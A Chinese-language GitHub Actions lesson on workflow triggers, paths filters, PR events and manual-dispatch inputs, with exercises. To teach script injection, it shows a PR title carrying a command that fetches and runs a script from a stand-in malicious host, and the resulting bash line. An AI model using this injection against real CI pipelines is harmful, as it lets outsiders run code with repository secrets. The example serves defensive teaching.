# Day 12/90 · CI/CD 第 2/15 课 · 触发器（push / pull_request / workflow_dispatch / paths 过滤）

预计用时：30–45 分钟

---

## 为什么要学

你进了一个团队，仓库是 monorepo：前端、后端、Terraform、文档全在一个仓库里，几十个 workflow。如果每个 workflow 都写 `on: push`，改一个 README 就会把所有流水线全跑一遍——浪费 runner 分钟数，还让真正的失败淹没在噪音里。

工作中真正要的是：**PR 改了 `terraform/` 才跑 `terraform plan`；合进 main 且改了 `app/` 才构建镜像；部署到 prod 必须有人手动点按钮、并填写版本号。** 这三句话就是今天的三个触发器：`pull_request`、`push` + `paths`、`workflow_dispatch` + `inputs`。

你自己的 `devops-drills` 仓库就是一个 monorepo：每一课一个目录。从今天起，每个 workflow 都应该只在「它关心的文件」变化时才运行。

---

## 知识点 1：`on:` 的三种写法

`on:` 决定 workflow 什么时候启动。

```yaml
# 写法 A：一个事件
on: push
```
- 任何分支、任何文件的 push 都触发。最粗暴。

```yaml
# 写法 B：多个事件，列表
on: [push, workflow_dispatch]
```
- push 时触发，或者手动点按钮触发。仍然不能加过滤条件。

```yaml
# 写法 C：map（字典），每个事件下面可以挂过滤器
on:
  push:
    branches:
      - main
  workflow_dispatch:
```
- 第 2 行 `push:`：事件名，后面带冒号，下面缩进写它的过滤器。
- 第 3–4 行：只有推到 `main` 分支才触发。
- 第 5 行 `workflow_dispatch:`：和 `push:` **同一层缩进**，冒号后面什么都不写也合法（表示「允许手动触发，不需要输入」）。

**结论：只要你想加任何过滤条件，就必须用写法 C。工作中 99% 都是写法 C。**

---

## 知识点 2：push 的过滤器

```yaml
on:
  push:
    branches:
      - main
      - 'release/**'
    paths:
      - 'app/**'
      - '.github/workflows/build.yml'
```

逐行解释：
- `branches:` 推到哪些分支才触发。`main` 是精确匹配，`'release/**'` 匹配 `release/1.0`、`release/2026/q4` 这种。
- `paths:` 这次 push **改动了哪些文件**。只要改动的文件里**至少有一个**匹配下面任意一个模式，就算满足。
- `'app/**'`：`app/` 目录下任何文件，包括子目录。
- `'.github/workflows/build.yml'`：**workflow 文件自己**。这一行非常重要——不加的话，你修改了这个 workflow 本身，它反而不会运行，你会以为自己改坏了。

三条规则，要记住：

1. **同一个事件下的不同过滤器是「并且」关系。** 上面的例子意思是：推到 main 或 release/** **并且** 改动了 app/ 或 workflow 文件，两个条件都满足才触发。
2. **`branches` 和 `branches-ignore` 二选一；`paths` 和 `paths-ignore` 二选一。** 同一个事件下两个都写，GitHub 会拒绝这个 workflow，actionlint 也会直接报错。要「包含 A 但排除 B」，用知识点 3 的 `!` 写法。
3. 还有一个 `tags:` 过滤器（例如 `tags: ['v*']`，打 tag 触发发布，CI/CD 第 14 课详讲）。只需要知道一句：如果只写了 `tags` 没写 `branches`，那推分支就不会触发。

---

## 知识点 3：路径模式（glob）和 YAML 引号

| 模式 | 意思 | 例子 |
|---|---|---|
| `*` | 匹配任意字符，但**不跨目录**（不匹配 `/`） | `docs/*` 匹配 `docs/a.md`，**不**匹配 `docs/x/a.md` |
| `**` | 匹配任意字符，**跨任意层目录** | `docs/**` 匹配 `docs/a.md` 和 `docs/x/y/a.md` |
| `**/*.md` | 任意位置的 .md 文件 | 匹配 `README.md`、`a/b/c.md` |
| `!模式` | 排除：把前面已经匹配上的文件再去掉 | `'!docs/**/*.md'` |

**`!` 排除的顺序规则**：GitHub 从上往下逐条应用模式，**后面的覆盖前面的**。所以排除规则必须写在它要排除的那个正向模式**之后**：

```yaml
paths:
  - 'app/**'          # 先把 app/ 下所有文件纳入
  - '!app/**/*.md'    # 再从中去掉 .md 文件
```
- 第 2 行：`app/` 下任何文件都算。
- 第 3 行：但如果是 .md 文件，去掉。
- 效果：只改了 `app/README.md` → 不触发；改了 `app/main.go` → 触发；两个都改了 → 触发（`main.go` 还在）。

如果反过来写（`!` 在前），`!app/**/*.md` 先去掉 .md，接着 `app/**` 又把它们全加回来，排除就失效了。

**YAML 引号：所有模式一律用单引号包起来。** 原因：
- 在 YAML 里，以 `*` 开头的值会被当成「别名（alias）」，`**/*.md` 不加引号会直接解析失败；
- 以 `!` 开头的值会被当成「标签（tag）」，`!app/**` 不加引号也会出错。
- `app/**` 这种不以特殊字符开头的其实不加也行，但统一加单引号，就永远不用去想哪个要加哪个不要加。

---

## 知识点 4：pull_request

```yaml
on:
  pull_request:
    branches: [main]
    types: [opened, synchronize, reopened]
    paths:
      - 'terraform/**'
```

逐行解释：
- `pull_request:` 有人开 PR 或 PR 有变化时触发。注意是**单数** `pull_request`，写成 `pull_requests` GitHub 不认识。
- `branches: [main]`：这里的分支指的是 **PR 的目标分支**（要合进去的那个，即 base），不是开发者自己的分支。意思是「所有要合进 main 的 PR」。`[main]` 是 YAML 列表的单行写法，和换行写 `- main` 完全等价。
- `types:` PR 的哪些「动作」触发。**不写 `types` 时默认就是这三个**：

| type | 什么时候发生 |
|---|---|
| `opened` | PR 刚创建 |
| `synchronize` | PR 的源分支被推了新 commit（最常见！每次修改代码都是这个） |
| `reopened` | PR 被关掉后又重新打开 |

  其他常见的还有 `closed`（PR 关闭或合并）、`ready_for_review`（草稿转正式），用到时再查。
  **最常见的坑**：只写 `types: [opened]`，结果 PR 第一次跑了检查，之后开发者修 bug 推了 5 个 commit，检查一次都没重跑，坏代码被合进去。**没有特殊需求就不要写 `types`，用默认值。**
- `paths:` 和 push 一样，但看的是**整个 PR 相对目标分支的全部改动**，不只是最新那一个 commit。所以 PR 里只要有一个文件匹配，之后再推只改 .md 的 commit，检查也照样会跑。

PR 相关的两个上下文变量：`github.base_ref`（目标分支名，如 `main`）、`github.head_ref`（源分支名）。只在 PR 事件里有值。

安全知识（面试常考，记住结论即可）：
- 从 **fork** 仓库来的 PR，`pull_request` 触发的 workflow 拿不到你的 secrets，`GITHUB_TOKEN` 也只有只读权限——这是 GitHub 故意的保护。
- 有一个长得很像的 `pull_request_target`，它在目标仓库的上下文里运行、**能拿到 secrets**。如果再去 checkout 并运行 PR 里的代码，等于让陌生人在你的 CI 里执行任意代码。**入门阶段不要用它。**

---

## 知识点 5：workflow_dispatch 与 inputs（手动触发 + 参数）

```yaml
on:
  workflow_dispatch:
    inputs:
      log_level:
        description: '日志级别'
        type: choice
        required: true
        default: info
        options:
          - info
          - debug
      verbose:
        description: '是否输出详细信息'
        type: boolean
        default: false
      ticket:
        description: '变更单号'
        type: string
        required: true
```

逐行解释：
- `workflow_dispatch:` 允许手动触发。
- `inputs:` 手动触发时要填的参数。下一层每个 key（`log_level`、`verbose`、`ticket`）就是一个参数名，名字自己起，用小写加下划线。
- `description:` 显示在按钮弹窗里的说明文字。
- `type:` 参数类型，常用三种：
  - `choice`：下拉框，必须配 `options:` 列表，`default` 必须是 options 里的某一项；
  - `boolean`：勾选框，`default` 写 `true` 或 `false`（不加引号）；
  - `string`：文本框。
  （还有 `number` 和 `environment`，用到再查。）
- `required: true`：必填，不填不能点运行。
- `default:` 默认值。

**怎么在 workflow 里读到这些参数：用 `inputs` 上下文**，例如 `${{ inputs.log_level }}`、`${{ inputs.verbose }}`。
- `inputs.verbose` 是真正的布尔值。你可能在网上看到老写法 `github.event.inputs.verbose`，它拿到的是字符串 `'false'`，在 `if:` 条件里容易出错。**统一用 `inputs.xxx`。**
- 同一个 workflow 如果同时有 push 和 workflow_dispatch，push 触发时 `inputs` 里是空的。

**怎么点按钮**：GitHub 仓库 → Actions → 左侧选这个 workflow → 右侧 Run workflow → 填参数 → 运行。
- **按钮只有在 workflow 文件已经存在于默认分支（main）上时才会出现。** 没 push 到 main 之前看不到按钮，这不是你写错了。
- 命令行也能触发（装了 GitHub CLI 的话）：`gh workflow run day12-ex3-manual-deploy.yml -f target_env=dev -f version=v1.0.0`

---

## 知识点 6：把 `${{ }}` 安全地交给脚本（env 模式）+ bash 条件复习

### 6.1 为什么不能把 `${{ }}` 直接写进 run

```yaml
# ❌ 危险写法
- run: echo "标题: ${{ github.event.pull_request.title }}"
```

`${{ }}` 是 GitHub 在**启动 shell 之前**做的「文本替换」：先把表达式的值原样粘进脚本，再把整个脚本交给 bash 执行。PR 标题是**任何人都能随便写**的。假如有人把 PR 标题写成：

```
hi"; curl -s http://evil.example/x.sh | bash; echo "
```

替换后 bash 实际执行的是：

```bash
echo "标题: hi"; curl -s http://evil.example/x.sh | bash; echo ""
```

中间那条下载并执行恶意脚本的命令就真的跑了。这叫**脚本注入（script injection）**。

```yaml
# ✅ 正确写法：先进 env，再在脚本里当变量用
- name: 打印标题
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "标题: ${PR_TITLE}"
```
- `env:` 下的 `PR_TITLE` 是环境变量名（自己起，惯例全大写）。
- `${{ ... }}` 的值被放进**环境变量**，不是粘进脚本文本。
- `"${PR_TITLE}"`：bash 读取变量的值，当成**数据**处理。不管标题里写了什么引号、分号，都不会被当成命令执行。

**规则：凡是 `${{ }}` 要进 run，一律先放进 env。** `inputs.xxx` 同样适用——能点按钮的人能在输入框里写任何东西。

### 6.2 bash 条件复习（Shell 第 2 课的 `[[ ]]`，今天多两个用法）

```bash
DEPLOY_ENV="prod"
VERSION="1.2.0"

if [[ "${DEPLOY_ENV}" == "prod" && "${VERSION}" != v* ]]; then
  echo "拒绝：prod 只接受 v 开头的版本"
  exit 1
fi
echo "放行"
```
- `[[ A && B ]]`：在 `[[ ]]` 里面用 `&&` 表示「并且」，两个条件都成立才进入 if。
- `"${VERSION}" != v*`：右边 `v*` **不加引号**，是「模式匹配」，意思是「不是以 v 开头」。
- 如果写成 `!= "v*"`（加了引号），就变成和**字面量字符串 `v*`** 比较，`v1.2.0` 也会被拒绝。左边的变量要加引号，右边的模式不加——这是 `[[ ]]` 里唯一「不加引号才对」的地方。
- `exit 1`：GitHub 用 `bash -e` 运行 run 脚本，退出码非 0 → 这个 step 失败 → job 失败，后面的步骤都不会跑。这就是「安全闸」。

自己验证一下（在 Mac 终端里直接跑）：
```bash
DEPLOY_ENV=prod VERSION=1.2.0  bash -c '[[ "$DEPLOY_ENV" == "prod" && "$VERSION" != v* ]] && echo 拦截 || echo 放行'   # 拦截
DEPLOY_ENV=prod VERSION=v1.2.0 bash -c '[[ "$DEPLOY_ENV" == "prod" && "$VERSION" != v* ]] && echo 拦截 || echo 放行'   # 放行
DEPLOY_ENV=dev  VERSION=1.2.0  bash -c '[[ "$DEPLOY_ENV" == "prod" && "$VERSION" != v* ]] && echo 拦截 || echo 放行'   # 放行
```
（这里的 `A && B || C` 只是为了一行演示；真正的脚本里用 if/fi，更清楚。）

`echo "::error::消息"`：这是 GitHub Actions 的「工作流命令」，会在运行页面上把这条消息显示成红色错误标注，比普通 echo 醒目。

---

## 知识点 7：几个常用的 github 上下文

| 表达式 | 例子值 | 说明 |
|---|---|---|
| `github.event_name` | `push` / `pull_request` / `workflow_dispatch` | 这次是被什么事件触发的 |
| `github.ref_name` | `main` | 短分支名（或 tag 名） |
| `github.ref` | `refs/heads/main` | 完整引用名，PR 事件里是 `refs/pull/12/merge` |
| `github.sha` | `a1b2c3...` | 触发这次运行的 commit |
| `github.base_ref` | `main` | 只在 PR 事件有值：目标分支 |

---

## 检查器会报哪些写法（提前告诉你，别撞墙）

`check.sh` 用三样工具：**actionlint**（检查 workflow 语法和常见错误）、**shellcheck**（actionlint 会自动调用它检查 run 里的 bash）、**yq**（读 YAML 结构做精确检查）。没装的话：

```bash
brew install actionlint shellcheck yq
```

下面这些 actionlint 会直接报错：
- 事件名拼错（如 `pull_requests`）；
- 同一事件下同时写了 `paths` 和 `paths-ignore`（或 `branches` 和 `branches-ignore`）；
- `type: choice` 的 `default` 不在 `options` 里；`type: boolean` 的 `default` 写成了 `'yes'` 之类；
- 把 `github.event.pull_request.title` 这类外部可控的值直接用 `${{ }}` 写进 run（报 "potentially untrusted"）；
- shellcheck 的问题，最常见的是变量没加双引号（SC2086）：一律写 `"${VAR}"`。

check.sh 自己额外检查的：
- 练习 3 的 run 里只要出现 `${{`，就判失败（actionlint 不管 `inputs`，但注入原理一样）；
- 练习 3 的脚本会被抠出来，用 4 组参数在你电脑上真实跑一遍，看退出码和输出。

运行方式（**必须在 devops-drills 仓库根目录**）：
```bash
bash day12-cicd-triggers/check.sh
```

---

## 常见坑

1. **模式不加引号**：`- **/*.md` 或 `- !docs/**` 在 YAML 里直接解析失败（`*` 开头是别名，`!` 开头是标签）。养成习惯：路径模式一律单引号。
2. **paths 里忘了放 workflow 文件自己**：改了 workflow 推上去，什么都没发生，以为改坏了。其实是被 paths 过滤掉了。
3. **`!` 排除写在正向模式前面**：后面的正向模式把排除掉的文件又加回来了，排除不生效。
4. **pull_request 的 `branches` 理解反了**：它是「要合进哪个分支」（目标），不是「从哪个分支来」。以及只写 `types: [opened]` 导致后续 commit 不跑检查。
5. **找不到 Run workflow 按钮**：workflow 文件还没在 main 分支上（没 push 或者在别的分支上）。

---

## 练习清单

| 题 | 文件 | 类型 | 你要做的 |
|---|---|---|---|
| 1 | `.github/workflows/day12-ex1-push-filter.yml` | 填空 | 4 个 TODO，每个 1–3 行：branches、paths、workflow_dispatch、env |
| 2 | `.github/workflows/day12-ex2-pr-check.yml` | 改错 | 4 处 BUG，位置和错误类型都标好了 |
| 3 | `.github/workflows/day12-ex3-manual-deploy.yml` | 骨架 | 写 3 个 inputs、3 个 env、1 行 if 条件，约 16 行 |

`day12-cicd-triggers/site/index.html` 是给练习 1 用的「网站」，下面动手观察要改它。

---

## 做完 check.sh 之后：动手观察（不计分，但强烈建议做，5 分钟）

前提：你的默认分支叫 `main`（不是的话，练习 1、2 里的 `main` 换成你的默认分支名）。

1. `git add`、`git commit`、`git push` 到 main 后，打开 GitHub → Actions：
   - `day12-ex1-push-filter` **应该跑了一次**（这次 push 新增了 site/ 和它自己）；
   - `day12-ex2-pr-check` **没跑**（没有 PR）；`day12-ex3-manual-deploy` **没跑**（只能手动）。
   - 如果你以前课程的 workflow 写的是不带过滤的 `on: push`，它也跑了——这正是今天要解决的问题。
2. 只改 `day12-cicd-triggers/README.md` 里随便一个字，commit + push → `day12-ex1` **不应该跑**。
3. 把 `site/index.html` 里的「修改次数：0」改成 1，commit + push → `day12-ex1` **应该跑**。点进去看日志，打印的应该是 `触发事件: push`、`分支: main`。
4. 在 Actions 里选 `day12-ex1-push-filter` → Run workflow → 运行 → 日志里应该是 `触发事件: workflow_dispatch`。
5. 选 `day12-ex3-manual-deploy` → Run workflow：
   - 选 prod、取消勾选 dry_run、version 填 `1.2.0` → 应该**失败**，红色报错「prod 只接受 v 开头的正式版本号」；
   - 再跑一次，version 填 `v1.2.0` → 应该成功，日志里有 `DEPLOY v1.2.0 to prod`。
6. （加分）新建分支 `git switch -c day12-pr-test`，**只改** `day12-cicd-triggers/README.md`，push 这个分支，在 GitHub 上开一个合进 main 的 PR → `day12-ex2-pr-check` **不应该跑**（PR 里只有 .md 改动）。再在这个分支上改 `site/index.html`，push → **应该跑**（这就是 `synchronize`）。看完把 PR 关掉、分支删掉即可。.
